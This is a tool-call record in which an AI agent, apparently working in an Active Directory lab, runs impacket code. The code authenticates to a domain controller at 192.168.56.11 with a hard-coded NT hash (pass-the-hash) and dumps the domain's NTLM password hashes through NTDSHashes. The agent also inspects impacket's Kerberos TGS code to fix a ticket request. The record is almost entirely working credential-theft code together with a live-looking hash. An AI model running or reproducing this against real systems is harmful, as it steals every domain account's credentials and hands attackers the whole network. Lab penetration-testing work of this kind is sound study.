# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"prog_ntdshashes_vss","params":{"accepted-exit-codes":"0,1","command":"cd /tmp \u0026\u0026 timeout 240 python3 - \u003c\u003c'PY'\nfrom binascii import unhexlify\nfrom impacket.smbconnection import SMBConnection\nfrom impacket.examples.secretsdump import RemoteOperations, NTDSHashes\nimport traceback\nNT=\"831486ac7f26860c9e2f51ac91e1a07a\"\ntry:\n    s=SMBConnection(\"192.168.56.11\",\"192.168.56.11\",sess_port=445,timeout=15)\n    s.login(\"robb.stark\",\"\",\"NORTH\",\"\",unhexlify(NT))\n    print(\"[+] smb admin session ok\", flush=True)\n    ro=RemoteOperations(s, False, \"192.168.56.11\")\n    ro.connect()\n    print(\"[+] RemoteOperations connected; machine=\", ro.getMachineName(), flush=True)\n    ntds=NTDSHashes(None, None, isRemote=True, remoteOps=ro, justNTLM=True, resumeSession=None, outputFileName=None, justDC=True, printUserStatus=True)\n    ntds.dump()\n    ro.finish()\nexcept Exception as e:\n    traceback.print_exc()\nPY","timeout":300},"reason":"程序化调用 NTDSHashes（VSS/DRSUAPI）从 .11 导出域哈希","tool_name":"bash"},{"identifier":"inspect_getkerberostgs","params":{"accepted-exit-codes":"0","command":"grep -n 'def getKerberosTGS' -A 45 /home/djx/.local/lib/python3.8/site-packages/impacket/krb5/kerberosv5.py | head -60","timeout":30},"reason":"查看 getKerberosTGS 实现以修正参数类型","tool_name":"bash"}],"identifier":"ntds_vss_and_tgs_src"}
```

